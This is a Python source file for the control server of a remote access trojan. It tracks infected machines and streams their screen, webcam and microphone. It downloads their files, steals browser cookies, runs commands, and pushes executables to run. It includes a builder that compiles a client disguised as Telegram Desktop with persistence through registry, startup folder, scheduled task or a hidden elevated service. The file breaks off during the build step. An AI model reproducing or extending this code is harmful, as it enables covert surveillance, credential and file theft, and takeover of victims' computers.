
import asyncio
import json
import struct
import time
import os
import io
import base64
import tempfile
import subprocess
import shutil
import uuid
from datetime import datetime
from pathlib import Path
from threading import Thread, Lock
from typing import Dict, Optional
from collections import defaultdict

from flask import Flask, render_template, jsonify, request, send_file
from flask_socketio import SocketIO, emit
from flask_cors import CORS
import mimetypes

TCP_HOST = '0.0.0.0'
TCP_PORT = 20169
WEB_PORT = 80

UPLOAD_FOLDER = Path('uploads')
UPLOAD_FOLDER.mkdir(exist_ok=True)

# Регистрируем MIME-тип для exe-файлов
mimetypes.add_type('application/vnd.microsoft.portable-executable', '.exe')

app = Flask(__name__,
            static_folder='static',
            static_url_path='/static',
            template_folder='templates')
app.config['SECRET_KEY'] = 'remote_access_secret_2024'
CORS(app)
socketio = SocketIO(app, cors_allowed_origins="*", max_http_buffer_size=50 * 1024 * 1024)

clients: Dict[str, Dict] = {}
clients_lock = Lock()

print("[INIT] Server starting...")

class ClientConnection:

    def __init__(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter, addr):
        self.reader = reader
        self.writer = writer
        self.addr = addr
        self.client_id: Optional[str] = None
        self.internal_id: str = str(uuid.uuid4())  # Уникальный внутренний ID для каждого подключения
        self.running = True
        
    async def send_message(self, data: dict):
        try:
            json_str = json.dumps(data, ensure_ascii=False)
            json_bytes = json_str.encode('utf-8')
            length_bytes = struct.pack('>I', len(json_bytes))
            
            self.writer.write(length_bytes + json_bytes)
            await self.writer.drain()
            return True
        except Exception as e:
            print(f"[TCP] Error sending to {self.client_id}: {e}")
            return False
            
    async def read_message(self) -> Optional[dict]:
        try:
            length_bytes = await self.reader.readexactly(4)
            if not length_bytes:
                return None
                
            message_length = struct.unpack('>I', length_bytes)[0]
            json_bytes = await self.reader.readexactly(message_length)
            json_str = json_bytes.decode('utf-8')
            return json.loads(json_str)
            
        except asyncio.IncompleteReadError:
            return None
        except Exception as e:
            print(f"[TCP] Error reading from {self.client_id}: {e}")
            return None
            
    async def handle(self):
        print(f"[TCP] New connection from {self.addr}")
        
        try:
            while self.running:
                message = await self.read_message()
                
                if message is None:
                    break
                    
                action = message.get('action')
                msg_type = message.get('type')
                
                if action == 'register':
                    await self.handle_registration(message)
                    
                elif msg_type == 'heartbeat':
                    await self.handle_heartbeat()
                    
                elif msg_type == 'screen':
                    await self.handle_screen_data(message)
                    
                elif msg_type == 'camera':
                    await self.handle_camera_data(message)
                    
                elif msg_type == 'audio' or msg_type == 'pcm_audio':
                    await self.handle_audio_data(message)
                    
                elif msg_type == 'system_audio' or msg_type == 'pcm_system_audio':
                    await self.handle_system_audio_data(message)
                    
                elif msg_type == 'file_list_response':
                    await self.handle_file_list(message)
                    
                elif msg_type == 'file_download_response':
                    await self.handle_file_data(message)
                    
                elif msg_type == 'folder_download_response':
                    await self.handle_folder_data(message)
                    
                elif msg_type == 'process_list_response':
                    await self.handle_process_list(message)


        except Exception as e:
            print(f"[TCP] Error handling {self.client_id}: {e}")

        finally:
            await self.disconnect()
            
    async def handle_registration(self, message: dict):
        original_client_id = message.get('client_id')  # Оригинальный client_id от клиента
        full_info = message.get('full_info', {})
        device_info = message.get('device_info', '')

        print(f"[TCP] Client registered: {original_client_id} (Internal ID: {self.internal_id})")
        print(f"      User: {full_info.get('user')}")
        print(f"      System: {full_info.get('system')}")
        print(f"      IP: {full_info.get('ip_address')}")

        with clients_lock:
            clients[self.internal_id] = {  # Используем внутренний ID для хранения
                'connection': self,
                'original_client_id': original_client_id,  # Сохраняем оригинальный ID
                'full_info': full_info,
                'device_info': device_info,
                'last_seen': time.time(),
                'online': True,
                'cached_data': {}
            }

        try:
            socketio.emit('new_client_connected', {
                'client_id': self.internal_id,  # Отправляем внутренний ID
                'original_client_id': original_client_id,  # Также отправляем оригинальный ID для отображения
                'user': full_info.get('user'),
                'device_info': full_info.get('system')
            })
            print(f"[SOCKETIO] Emitted new_client_connected for {self.internal_id}")
        except Exception as e:
            print(f"[SOCKETIO] Error emitting: {e}")
        
    async def handle_heartbeat(self):
        if self.internal_id:
            with clients_lock:
                if self.internal_id in clients:
                    clients[self.internal_id]['last_seen'] = time.time()
                    clients[self.internal_id]['online'] = True
                    
    async def handle_screen_data(self, message: dict):
        if not self.internal_id:
            return

        screen_data = message.get('data')

        with clients_lock:
            if self.internal_id in clients:
                clients[self.internal_id]['cached_data']['screen'] = screen_data

        socketio.emit('screen_chunk', {
            'client_id': self.internal_id,
            'data': screen_data
        })
        
    async def handle_camera_data(self, message: dict):
        if not self.internal_id:
            return

        camera_data = message.get('data')

        with clients_lock:
            if self.internal_id in clients:
                clients[self.internal_id]['cached_data']['camera'] = camera_data

        socketio.emit('camera_chunk', {
            'client_id': self.internal_id,
            'data': camera_data
        })
        
    async def handle_audio_data(self, message: dict):
        if not self.internal_id:
            return

        socketio.emit('pcm_audio', {
            'client_id': self.internal_id,
            'data': message.get('data'),
            'format': message.get('format', {})
        })
        
    async def handle_system_audio_data(self, message: dict):
        if not self.internal_id:
            return

        socketio.emit('pcm_system_audio', {
            'client_id': self.internal_id,
            'data': message.get('data'),
            'format': message.get('format', {})
        })
        
    async def handle_file_list(self, message: dict):
        if not self.internal_id:
            return

        with clients_lock:
            if self.internal_id in clients:
                clients[self.internal_id]['cached_data']['file_list'] = message.get('data', [])
                
    async def handle_file_data(self, message: dict):
        if not self.internal_id:
            return

        with clients_lock:
            if self.internal_id in clients:
                clients[self.internal_id]['cached_data']['file_download'] = message.get('data')
                
    async def handle_folder_data(self, message: dict):
        if not self.internal_id:
            return

        with clients_lock:
            if self.internal_id in clients:
                clients[self.internal_id]['cached_data']['folder_download'] = message.get('data')
                
    async def handle_process_list(self, message: dict):
        if not self.internal_id:
            return

        with clients_lock:
            if self.internal_id in clients:
                clients[self.internal_id]['cached_data']['process_list'] = message.get('data', [])

                
    async def disconnect(self):
        self.running = False

        if self.internal_id:
            print(f"[TCP] Client disconnected: {self.internal_id}")

            with clients_lock:
                if self.internal_id in clients:
                    clients[self.internal_id]['online'] = False
                    clients[self.internal_id]['connection'] = None

        try:
            self.writer.close()
            await self.writer.wait_closed()
        except:
            pass


async def handle_tcp_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
    addr = writer.get_extra_info('peername')
    client = ClientConnection(reader, writer, addr)
    await client.handle()


async def start_tcp_server():
    try:
        server = await asyncio.start_server(handle_tcp_client, TCP_HOST, TCP_PORT)
        addrs = ', '.join(str(sock.getsockname()) for sock in server.sockets)
        print(f'[TCP] Server listening on {addrs}')

        async with server:
            await server.serve_forever()
    except OSError as e:
        if e.errno == 10048:  # Address already in use
            print(f'[TCP] Port {TCP_PORT} is already in use. Please make sure no other instance is running.')
        else:
            print(f'[TCP] Error starting server: {e}')
        raise


def run_tcp_server():
    try:
        asyncio.run(start_tcp_server())
    except OSError as e:
        if e.errno == 10048:  # Address already in use
            print(f"[TCP] Port {TCP_PORT} is already in use. Please make sure no other instance is running.")
        else:
            print(f"[TCP] Error starting server: {e}")
    except KeyboardInterrupt:
        print("[TCP] Server stopped")
    except Exception as e:
        print(f"[TCP] Unexpected error: {e}")


@app.route('/')
def index():
    return render_template('index.html')


@app.route('/api/clients', methods=['GET'])
def get_clients():
    with clients_lock:
        clients_data = {}
        for internal_id, data in clients.items():
            clients_data[internal_id] = {
                'online': data['online'],
                'last_seen': data['last_seen'],
                'original_client_id': data.get('original_client_id', ''),  # Добавляем оригинальный ID
                'device_info': data.get('device_info', ''),
                'full_info': data['full_info']
            }

    print(f"[API] /api/clients called, returning {len(clients_data)} clients")
    return jsonify({'clients': clients_data})


@app.route('/api/clients/<client_id>', methods=['DELETE'])
def delete_client(client_id):
    with clients_lock:
        if client_id in clients:
            if clients[client_id].get('connection'):
                try:
                    asyncio.run(clients[client_id]['connection'].disconnect())
                except:
                    pass
            del clients[client_id]
            print(f"[API] Deleted client {client_id}")
            return jsonify({'success': True})
    return jsonify({'error': 'Client not found'}), 404


@app.route('/send_command', methods=['POST'])
def send_command():
    target = request.form.get('target')
    command = request.form.get('command')

    print(f"[API] /send_command called: target={target}, command={command}")

    if not target or not command:
        return jsonify({'error': 'Missing parameters'}), 400

    with clients_lock:
        if target not in clients:
            return jsonify({'error': 'Client not found'}), 404

        connection = clients[target]['connection']
        if not connection or not clients[target]['online']:
            return jsonify({'error': 'Client offline'}), 503

    async def send_async():
        await connection.send_message({'type': 'command', 'payload': command})

    try:
        asyncio.run(send_async())
        print(f"[API] Command sent successfully to {target}")
        return jsonify({'success': True})
    except Exception as e:
        print(f"[API] Error sending command: {e}")
        return jsonify({'error': str(e)}), 500


# Дополнительный маршрут для отправки команд напрямую из других частей приложения
def send_command_to_client(client_id, command):
    with clients_lock:
        if client_id not in clients:
            print(f"[COMMAND] Client {client_id} not found")
            return False

        connection = clients[client_id]['connection']
        if not connection or not clients[client_id]['online']:
            print(f"[COMMAND] Client {client_id} is offline")
            return False

    async def send_async():
        return await connection.send_message({'type': 'command', 'payload': command})

    try:
        # Используем asyncio.run() для запуска асинхронной функции
        result = asyncio.run(send_async())
        print(f"[COMMAND] Command '{command}' sent successfully to {client_id}")
        return result
    except Exception as e:
        print(f"[COMMAND] Error sending command to {client_id}: {e}")
        return False


@app.route('/api/statistics', methods=['GET'])
def get_statistics():
    with clients_lock:
        online = sum(1 for c in clients.values() if c['online'])
        total = len(clients)
        offline = total - online

        os_dist = defaultdict(int)
        device_dist = defaultdict(int)
        country_markers = defaultdict(int)
        clients_with_cookies = 0
        clients_with_passwords = 0

        for client in clients.values():
            info = client['full_info']

            system = info.get('system', 'Unknown')
            if 'Windows' in system:
                os_dist['Windows'] += 1
            elif 'Linux' in system:
                os_dist['Linux'] += 1
            elif 'Mac' in system:
                os_dist['macOS'] += 1
            else:
                os_dist['Other'] += 1

            device_type = info.get('device_type', 'Desktop')
            device_dist[device_type] += 1

            language = info.get('language', '')
            if '-' in language:
                country_code = language.split('-')[-1].upper()
                country_markers[country_code] += 1

    LOCALE_TO_COUNTRY = {
        'US': 'USA', 'GB': 'United Kingdom', 'DE': 'Germany', 'FR': 'France',
        'RU': 'Russia', 'CN': 'China', 'JP': 'Japan', 'BR': 'Brazil',
    }

    country_dist = {LOCALE_TO_COUNTRY.get(code, code): count for code, count in country_markers.items()}

    return jsonify({
        'online_devices': online,
        'offline_devices': offline,
        'total_devices': total,
        'clients_with_cookies': clients_with_cookies,
        'os_distribution': dict(os_dist),
        'device_type_distribution': dict(device_dist),
        'country_distribution': country_dist,
        'country_markers': dict(country_markers)
    })


@app.route('/api/filemanager/list/<client_id>', methods=['GET'])
def filemanager_list(client_id):
    path = request.args.get('path', '')
    
    with clients_lock:
        if client_id not in clients:
            return jsonify({'error': 'Client not found'}), 404
            
        connection = clients[client_id]['connection']
        if not connection or not clients[client_id]['online']:
            return jsonify({'error': 'Client offline'}), 503
            
        clients[client_id]['cached_data']['file_list'] = None
        
    async def get_files():
        await connection.send_message({'type': 'command', 'payload': f'filemanager:list:{path}'})
        
        for _ in range(50):
            await asyncio.sleep(0.1)
            with clients_lock:
                if client_id in clients and clients[client_id]['cached_data'].get('file_list') is not None:
                    return clients[client_id]['cached_data']['file_list']
                    
        return None
        
    files = asyncio.run(get_files())
    
    if files is not None:
        return jsonify(files)
    else:
        return jsonify({'error': 'Timeout'}), 408


@app.route('/api/filemanager/download/<client_id>', methods=['GET'])
def filemanager_download(client_id):
    path = request.args.get('path', '')
    
    if not path:
        return jsonify({'error': 'Path required'}), 400
        
    with clients_lock:
        if client_id not in clients:
            return jsonify({'error': 'Client not found'}), 404
            
        connection = clients[client_id]['connection']
        if not connection or not clients[client_id]['online']:
            return jsonify({'error': 'Client offline'}), 503
            
        clients[client_id]['cached_data']['file_download'] = None
        
    async def get_file():
        await connection.send_message({'type': 'command', 'payload': f'filemanager:download:{path}'})
        
        for _ in range(300):
            await asyncio.sleep(0.1)
            with clients_lock:
                if client_id in clients and clients[client_id]['cached_data'].get('file_download'):
                    return clients[client_id]['cached_data']['file_download']
                    
        return None
        
    file_data = asyncio.run(get_file())
    
    if file_data:
        file_bytes = base64.b64decode(file_data['content_base64'])
        filename = file_data.get('filename', 'download')
        
        return send_file(
            io.BytesIO(file_bytes),
            as_attachment=True,
            download_name=filename,
            mimetype='application/octet-stream'
        )
    else:
        return jsonify({'error': 'Timeout'}), 408


@app.route('/api/filemanager/download_folder/<client_id>', methods=['GET'])
def filemanager_download_folder(client_id):
    path = request.args.get('path', '')
    
    if not path:
        return jsonify({'error': 'Path required'}), 400
        
    with clients_lock:
        if client_id not in clients:
            return jsonify({'error': 'Client not found'}), 404
            
        connection = clients[client_id]['connection']
        if not connection or not clients[client_id]['online']:
            return jsonify({'error': 'Client offline'}), 503
            
        clients[client_id]['cached_data']['folder_download'] = None
        
    async def get_folder():
        await connection.send_message({'type': 'command', 'payload': f'filemanager:download_folder:{path}'})
        
        for _ in range(600):
            await asyncio.sleep(0.1)
            with clients_lock:
                if client_id in clients and clients[client_id]['cached_data'].get('folder_download'):
                    return clients[client_id]['cached_data']['folder_download']
                    
        return None
        
    folder_data = asyncio.run(get_folder())
    
    if folder_data:
        zip_bytes = base64.b64decode(folder_data['content_base64'])
        filename = folder_data.get('filename', 'folder.zip')
        
        return send_file(
            io.BytesIO(zip_bytes),
            as_attachment=True,
            download_name=filename,
            mimetype='application/zip'
        )
    else:
        return jsonify({'error': 'Timeout'}), 408


@app.route('/api/processes/list/<client_id>', methods=['GET'])
def processes_list(client_id):
    with clients_lock:
        if client_id not in clients:
            return jsonify({'error': 'Client not found'}), 404

        connection = clients[client_id]['connection']
        if not connection or not clients[client_id]['online']:
            return jsonify({'error': 'Client offline'}), 503

        clients[client_id]['cached_data']['process_list'] = None

    async def get_processes():
        await connection.send_message({'type': 'command', 'payload': 'processes:list'})

        for _ in range(50):
            await asyncio.sleep(0.1)
            with clients_lock:
                if client_id in clients and clients[client_id]['cached_data'].get('process_list'):
                    return clients[client_id]['cached_data']['process_list']

        return None

    processes = asyncio.run(get_processes())

    if processes is not None:
        return jsonify(processes)
    else:
        return jsonify({'error': 'Timeout'}), 408


@app.route('/api/cookies/list/<client_id>', methods=['GET'])
def cookies_list(client_id):
    with clients_lock:
        if client_id not in clients:
            return jsonify({'error': 'Client not found'}), 404

        connection = clients[client_id]['connection']
        if not connection or not clients[client_id]['online']:
            return jsonify({'error': 'Client offline'}), 503

        clients[client_id]['cached_data']['cookies'] = None

    print(f"[API] Request to get cookies for client {client_id}")

    # Используем новую функцию для отправки команды
    success = send_command_to_client(client_id, 'cookies:get_all')
    if not success:
        print(f"[API] Failed to send cookies:get_all command to client {client_id}")
        return jsonify({'error': 'Failed to send command to client'}), 503

    print(f"[API] Successfully sent cookies:get_all command to client {client_id}")

    # Ждем получения данных с использованием асинхронного ожидания
    start_time = time.time()
    timeout = 30  # 30 секунд

    print(f"[API] Starting to wait for cookies data from {client_id}")
    while time.time() - start_time < timeout:
        time.sleep(0.1)  # неблокирующее ожидание
        with clients_lock:
            if client_id in clients and clients[client_id]['cached_data'].get('cookies'):
                print(f"[COOKIES] Successfully retrieved cookies for client {client_id}")
                return jsonify(clients[client_id]['cached_data']['cookies'])

    print(f"[COOKIES] Timeout retrieving cookies for client {client_id}")

    # Если таймаут произошел, проверим, есть ли какая-либо активность от клиента
    with clients_lock:
        if client_id in clients:
            last_seen = clients[client_id].get('last_seen', 0)
            print(f"[COOKIES] Last seen for client {client_id}: {time.ctime(last_seen) if last_seen else 'Never'}")

    return jsonify({'error': 'Timeout'}), 408




@app.route('/api/upload_and_execute', methods=['POST'])
def upload_and_execute():
    if 'file' not in request.files:
        return jsonify({'error': 'No file provided'}), 400

    file = request.files['file']
    target = request.form.get('target')

    if not target:
        return jsonify({'error': 'No target specified'}), 400

    filename = file.filename
    filepath = UPLOAD_FOLDER / filename
    file.save(str(filepath))

    server_host = request.host.split(':')[0]
    file_url = f'http://{server_host}:{WEB_PORT}/uploads/{filename}'

    with clients_lock:
        if target not in clients:
            return jsonify({'error': 'Client not found'}), 404

        connection = clients[target]['connection']
        if not connection or not clients[target]['online']:
            return jsonify({'error': 'Client offline'}), 503

    async def send_file():
        await connection.send_message({
            'type': 'command',
            'payload': f'execute:{file_url}'
        })

    asyncio.run(send_file())

    return jsonify({'success': True, 'filename': filename})


@app.route('/uploads/<filename>')
def serve_upload(filename):
    filepath = UPLOAD_FOLDER / filename
    if filepath.exists():
        response = send_file(str(filepath))
        # Добавляем заголовки для обхода ограничений браузеров
        response.headers['X-Content-Type-Options'] = 'nosniff'
        return response
    return jsonify({'error': 'File not found'}), 404


@app.route('/uploads/stealer_build/<filename>')
def serve_stealer_build(filename):
    stealer_build_path = UPLOAD_FOLDER / 'stealer_build' / filename
    if stealer_build_path.exists():
        response = send_file(str(stealer_build_path))
        # Добавляем заголовки для обхода ограничений браузеров
        response.headers['X-Content-Type-Options'] = 'nosniff'
        return response
    return jsonify({'error': 'File not found'}), 404


@app.route('/api/troll/wallpaper', methods=['POST'])
def troll_wallpaper():
    if 'file' not in request.files:
        return jsonify({'error': 'No file provided'}), 400
        
    file = request.files['file']
    target = request.form.get('target')
    
    if not target:
        return jsonify({'error': 'No target specified'}), 400
    
    filename = file.filename
    filepath = UPLOAD_FOLDER / filename
    file.save(str(filepath))
    
    server_host = request.host.split(':')[0]
    file_url = f'http://{server_host}:{WEB_PORT}/uploads/{filename}'
        
    with clients_lock:
        if target not in clients or not clients[target]['online']:
            return jsonify({'error': 'Client offline'}), 503
            
        connection = clients[target]['connection']
        
    async def send_wallpaper():
        await connection.send_message({
            'type': 'command',
            'payload': f'troll:wallpaper:{file_url}'
        })
        
    asyncio.run(send_wallpaper())
    
    return jsonify({'success': True})


@app.route('/api/troll/sound', methods=['POST'])
def troll_sound():
    if 'file' not in request.files:
        return jsonify({'error': 'No file provided'}), 400
        
    file = request.files['file']
    target = request.form.get('target')
    
    if not target:
        return jsonify({'error': 'No target specified'}), 400
    
    filename = file.filename
    filepath = UPLOAD_FOLDER / filename
    file.save(str(filepath))
    
    server_host = request.host.split(':')[0]
    file_url = f'http://{server_host}:{WEB_PORT}/uploads/{filename}'
        
    with clients_lock:
        if target not in clients or not clients[target]['online']:
            return jsonify({'error': 'Client offline'}), 503
            
        connection = clients[target]['connection']
        
    async def send_sound():
        await connection.send_message({
            'type': 'command',
            'payload': f'troll:play_sound:{file_url}'
        })
        
    asyncio.run(send_sound())
    
    return jsonify({'success': True})


# Client Builder API Routes
BUILDER_DIR = Path('builder_files')
BUILDER_DIR.mkdir(exist_ok=True)

@app.route('/api/build_client', methods=['POST'])
def build_client():
    try:
        data = request.get_json()
        server_ip = data.get('server_ip', '192.168.119.1')
        server_port = data.get('server_port', 20169)
        client_name = data.get('client_name', 'VanishClient')
        persistence = data.get('persistence', True)
        elevation = data.get('elevation', True)
        registry_type = data.get('registry_type', 'HKCU')  # Default to HKCU
        startup_method = data.get('startup_method', 'registry_hkcu')
        startup_delay = data.get('startup_delay', 0)
        autorun_persistence = data.get('autorun_persistence', persistence)
        autorun_elevation = data.get('autorun_elevation', elevation)

        # Validate inputs
        if not server_ip or not server_port:
            return jsonify({'error': 'Server IP and port are required'}), 400

        # Create a temporary directory for the build
        temp_dir = Path(tempfile.mkdtemp(prefix='vanish_build_'))

        try:
            # Copy the client template from win-x64
            source_client_dir = Path('../win-x64/Krampus/Client')
            if not source_client_dir.exists():
                # If the relative path doesn't work, try absolute path
                source_client_dir = Path('D:/!все для ратинга/!read the readme first/!ratki/vanish-rat/win-x64/Krampus/Client')
                if not source_client_dir.exists():
                    return jsonify({'error': 'Client source files not found'}), 500

            # Copy the entire client directory to temp location
            temp_client_dir = temp_dir / 'Client'
            shutil.copytree(source_client_dir, temp_client_dir)

            # Update the Constants.cs file with the provided server details
            constants_file = temp_client_dir / 'Telegram_Desktop.Core' / 'Constants.cs'
            if constants_file.exists():
                with open(constants_file, 'r', encoding='utf-8') as f:
                    content = f.read()

                # Replace the server IP and port
                content = content.replace(f'public static readonly string SERVER_IP = "192.168.119.1";',
                                         f'public static readonly string SERVER_IP = "{server_ip}";')
                content = content.replace('public static readonly int SERVER_PORT = 20169;',
                                         f'public static readonly int SERVER_PORT = {server_port};')

                with open(constants_file, 'w', encoding='utf-8') as f:
                    f.write(content)

            # Update AutoStartupManager based on the selected startup method
            startup_manager_file = temp_client_dir / 'Telegram_Desktop.System' / 'AutoStartupManager.cs'
            if startup_manager_file.exists():
                with open(startup_manager_file, 'r', encoding='utf-8') as f:
                    content = f.read()

                # Define different implementations based on the selected startup method
                if startup_method == 'registry_hklm':
                    # Replace with HKEY_LOCAL_MACHINE implementation
                    content = content.replace('Registry.CurrentUser', 'Registry.LocalMachine')
                elif startup_method == 'registry_hkcu':
                    # Ensure it uses HKEY_CURRENT_USER
                    content = content.replace('Registry.LocalMachine', 'Registry.CurrentUser')
                elif startup_method == 'startup_folder':
                    # Replace with startup folder implementation
                    startup_folder_implementation = '''        public static void SetupAutoStartup()
        {
            try
            {
                // Copy the executable to the startup folder
                string startupPath = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.Startup),
                    ApplicationName + ".exe"
                );

                string currentExePath = Application.ExecutablePath;

                // Only copy if files are different
                if (!File.Exists(startupPath) || !AreFilesIdentical(currentExePath, startupPath))
                {
                    File.Copy(currentExePath, startupPath, true);
                }
            }
            catch (Exception ex)
            {
                // Log or handle exceptions as needed
            }
        }

        public static void RemoveAutoStartup()
        {
            try
            {
                string startupPath = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.Startup),
                    ApplicationName + ".exe"
                );

                if (File.Exists(startupPath))
                {
                    File.Delete(startupPath);
                }
            }
            catch (Exception ex)
            {
                // Handle exceptions as needed
            }
        }

        private static bool AreFilesIdentical(string file1, string file2)
        {
            var info1 = new FileInfo(file1);
            var info2 = new FileInfo(file2);

            if (info1.Length != info2.Length)
                return false;

            return File.ReadLines(file1).SequenceEqual(File.ReadLines(file2));
        }'''
                    # Replace the entire SetupAutoStartup and RemoveAutoStartup methods
                    lines = content.split('\n')
                    new_lines = []
                    skip_setup_method = False
                    skip_remove_method = False

                    for line in lines:
                        if 'public static void SetupAutoStartup()' in line:
                            skip_setup_method = True
                            new_lines.append(line)  # Keep the method signature
                            # Add the new implementation
                            for impl_line in startup_folder_implementation.split('\n'):
                                new_lines.append(impl_line)
                            continue
                        elif 'public static void RemoveAutoStartup()' in line:
                            skip_remove_method = True  # Skip this method since it's included in the implementation above
                            continue
                        elif skip_setup_method and line.strip() == '{':
                            continue  # Skip opening brace
                        elif skip_setup_method:
                            if line.strip() == '}':
                                skip_setup_method = False  # End of method
                            continue  # Skip all content inside the method
                        elif skip_remove_method:
                            if line.strip() == '}':
                                skip_remove_method = False  # End of method
                            continue  # Skip all content inside the method

                        if not skip_setup_method and not skip_remove_method:
                            new_lines.append(line)

                    content = '\n'.join(new_lines)

                elif startup_method == 'task_scheduler':
                    # Replace with Task Scheduler implementation
                    task_scheduler_implementation = '''        public static void SetupAutoStartup()
        {
            try
            {
                using (TaskService ts = new TaskService())
                {
                    // Check if task already exists
                    Task existingTask = ts.RootFolder.Tasks.FirstOrDefault(t => t.Name == ApplicationName);
                    if (existingTask != null)
                    {
                        ts.RootFolder.DeleteTask(ApplicationName);
                    }

                    // Create new task
                    TaskDefinition td = ts.NewTask();
                    td.RegistrationInfo.Description = "Auto-start application";
                    td.Principal.LogonType = TaskLogonType.InteractiveToken;
                    td.Settings.DisallowStartIfOnBatteries = false;
                    td.Settings.StopIfGoingOnBatteries = false;
                    td.Settings.ExecutionTimeLimit = TimeSpan.Zero;
                    td.Settings.RestartCount = 3;
                    td.Settings.RestartInterval = TimeSpan.FromMinutes(1);

                    // Trigger: At startup
                    td.Triggers.Add(new BootTrigger());

                    // Action: Start the application
                    td.Actions.Add(new ExecAction($"\"{Application.ExecutablePath}\""));

                    // Register the task
                    ts.RootFolder.RegisterTaskDefinition(ApplicationName, td);
                }
            }
            catch (Exception ex)
            {
                // Log or handle exceptions as needed
            }
        }

        public static void RemoveAutoStartup()
        {
            try
            {
                using (TaskService ts = new TaskService())
                {
                    if (ts.RootFolder.Tasks.Any(t => t.Name == ApplicationName))
                    {
                        ts.RootFolder.DeleteTask(ApplicationName);
                    }
                }
            }
            catch (Exception ex)
            {
                // Handle exceptions as needed
            }
        }'''
                    # Replace the entire SetupAutoStartup and RemoveAutoStartup methods
                    lines = content.split('\n')
                    new_lines = []
                    skip_setup_method = False
                    skip_remove_method = False

                    for line in lines:
                        if 'public static void SetupAutoStartup()' in line:
                            skip_setup_method = True
                            new_lines.append(line)  # Keep the method signature
                            # Add the new implementation
                            for impl_line in task_scheduler_implementation.split('\n'):
                                new_lines.append(impl_line)
                            continue
                        elif 'public static void RemoveAutoStartup()' in line:
                            skip_remove_method = True  # Skip this method since it's included in the implementation above
                            continue
                        elif skip_setup_method and line.strip() == '{':
                            continue  # Skip opening brace
                        elif skip_setup_method:
                            if line.strip() == '}':
                                skip_setup_method = False  # End of method
                            continue  # Skip all content inside the method
                        elif skip_remove_method:
                            if line.strip() == '}':
                                skip_remove_method = False  # End of method
                            continue  # Skip all content inside the method

                        if not skip_setup_method and not skip_remove_method:
                            new_lines.append(line)

                    content = '\n'.join(new_lines)

                    # Add required using statement for Task Scheduler
                    if 'using Microsoft.Win32.TaskScheduler;' not in content:
                        content = content.replace(
                            'using Microsoft.Win32;',
                            'using Microsoft.Win32;\nusing Microsoft.Win32.TaskScheduler;'
                        )

                elif startup_method == 'service':
                    # Replace with Windows Service implementation
                    service_implementation = '''        public static void SetupAutoStartup()
        {
            try
            {
                // For service implementation, we need to install and start a Windows service
                // This is a simplified implementation - in practice, you'd need a separate service executable
                // or use a service wrapper library
                string serviceName = ApplicationName;
                string exePath = $"\"{Application.ExecutablePath}\"";

                // Create a batch file to install and start the service
                string batchContent = $"sc create \\"{serviceName}\\" binPath= {exePath} start= auto DisplayName= \\"{serviceName}\\"\\r\\nsc start \\"{serviceName}\\"";
                string batchPath = Path.Combine(Path.GetTempPath(), $"{serviceName}_install.bat");

                File.WriteAllText(batchPath, batchContent);

                // Execute the batch file
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = batchPath,
                    UseShellExecute = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    Verb = "runas" // Run as administrator
                };

                using (Process proc = Process.Start(psi))
                {
                    proc.WaitForExit();
                }

                // Delete the batch file after execution
                File.Delete(batchPath);
            }
            catch (Exception ex)
            {
                // Log or handle exceptions as needed
            }
        }

        public static void RemoveAutoStartup()
        {
            try
            {
                string serviceName = ApplicationName;

                // Stop and delete the service
                string batchContent = $"sc stop \\"{serviceName}\\"\\r\\nsc delete \\"{serviceName}\\"";
                string batchPath = Path.Combine(Path.GetTempPath(), $"{serviceName}_uninstall.bat");

                File.WriteAllText(batchPath, batchContent);

                // Execute the batch file
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = batchPath,
                    UseShellExecute = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    Verb = "runas" // Run as administrator
                };

                using (Process proc = Process.Start(psi))
                {
                    proc.WaitForExit();
                }

                // Delete the batch file after execution
                File.Delete(batchPath);
            }
            catch (Exception ex)
            {
                // Handle exceptions as needed
            }
        }'''
                    # Replace the entire SetupAutoStartup and RemoveAutoStartup methods
                    lines = content.split('\n')
                    new_lines = []
                    skip_setup_method = False
                    skip_remove_method = False

                    for line in lines:
                        if 'public static void SetupAutoStartup()' in line:
                            skip_setup_method = True
                            new_lines.append(line)  # Keep the method signature
                            # Add the new implementation
                            for impl_line in service_implementation.split('\n'):
                                new_lines.append(impl_line)
                            continue
                        elif 'public static void RemoveAutoStartup()' in line:
                            skip_remove_method = True  # Skip this method since it's included in the implementation above
                            continue
                        elif skip_setup_method and line.strip() == '{':
                            continue  # Skip opening brace
                        elif skip_setup_method:
                            if line.strip() == '}':
                                skip_setup_method = False  # End of method
                            continue  # Skip all content inside the method
                        elif skip_remove_method:
                            if line.strip() == '}':
                                skip_remove_method = False  # End of method
                            continue  # Skip all content inside the method

                        if not skip_setup_method and not skip_remove_method:
                            new_lines.append(line)

                    content = '\n'.join(new_lines)

                # Apply persistence settings
                if not autorun_persistence:
                    # Replace the SetupAutoStartup method with an empty implementation
                    # This will effectively disable the auto-startup functionality
                    lines = content.split('\n')
                    new_lines = []
                    inside_setup_method = False
                    method_indent = ""

                    for line in lines:
                        if 'public static void SetupAutoStartup()' in line:
                            inside_setup_method = True
                            method_indent = line[:len(line) - len(line.lstrip())]
                            new_lines.append(line)
                            new_lines.append(method_indent + "{")
                            new_lines.append(method_indent + "    // Persistence disabled by builder")
                            new_lines.append(method_indent + "}")
                        elif inside_setup_method and '{' in line:
                            # Skip the original method content
                            continue
                        elif inside_setup_method and '}' in line:
                            # End of method reached, continue with normal processing
                            inside_setup_method = False
                            continue
                        elif not inside_setup_method:
                            new_lines.append(line)

                    content = '\n'.join(new_lines)

                with open(startup_manager_file, 'w', encoding='utf-8') as f:
                    f.write(content)

            # Build the client using dotnet
            client_proj = temp_client_dir / 'Client.csproj'
            if not client_proj.exists():
                return jsonify({'error': 'Client project file not found'}), 500

            # Create the output directory
            output_dir = BUILDER_DIR / f'build_{int(time.time())}'
            output_dir.mkdir(exist_ok=True)

            # Build the client executable
            build_cmd = [
                'dotnet', 'publish',
                str(client_proj),
                '--configuration', 'Release',
                '--output', str(output_dir),
                '--runtime', 'win-x64',
                '--self-contained',
                '/p:PublishSingleFile=true',
                '/p:IncludeAllContentForSelfExtract=true'
            ]

            result = subprocess.run(
                build_cmd,
                capture_output=True,
                text=True,
                timeout=300  # 5 minute timeout
            )

            if result.returncode != 0:
                print(f"[BUILD] Build failed: {result.stderr}")
